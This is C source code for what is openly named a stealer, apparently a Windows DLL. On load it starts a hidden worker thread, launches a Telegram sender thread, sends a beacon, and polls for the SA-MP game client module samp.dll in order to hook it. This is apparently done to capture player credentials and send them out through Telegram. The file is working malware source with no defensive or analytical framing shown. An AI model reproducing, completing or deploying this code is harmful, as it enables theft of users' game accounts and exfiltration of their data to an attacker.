#include "stealer.h"
#include "telegram.h"
#include "util.h"

#include <string.h>

static DWORD WINAPI stealer_worker(LPVOID param) {
    HMODULE self = (HMODULE)param;
    char dir[MAX_PATH];
    HMODULE samp = NULL;
    DWORD last_samp = 0;

    tg_config_init(self, dir, sizeof(dir));
    debug_log("worker started, dll dir=%s", dir);

    if (!tg_queue_init()) {
        debug_log("queue init failed");
    }
    {
        HANDLE sender = CreateThread(NULL, 0, tg_sender_thread, NULL, 0, NULL);
        if (sender) CloseHandle(sender);
        else debug_log("sender thread create failed");
    }
    samp_send_dll_beacon();

    for (;;) {
        HMODULE h = GetModuleHandleA("samp.dll");
        if (h && (DWORD)h != last_samp) {
            last_samp = (DWORD)h;
            debug_log("samp.dll found at %p", h);
            samp_install(h);
        }
        Sleep(250);
    }
    return 0;
}

void stealer_on_attach(HMODULE self) {
    HANDLE t = CreateThread(NULL, 0, stealer_worker, (LPVOID)self, 0, NULL);
    if (t) CloseHandle(t);
}
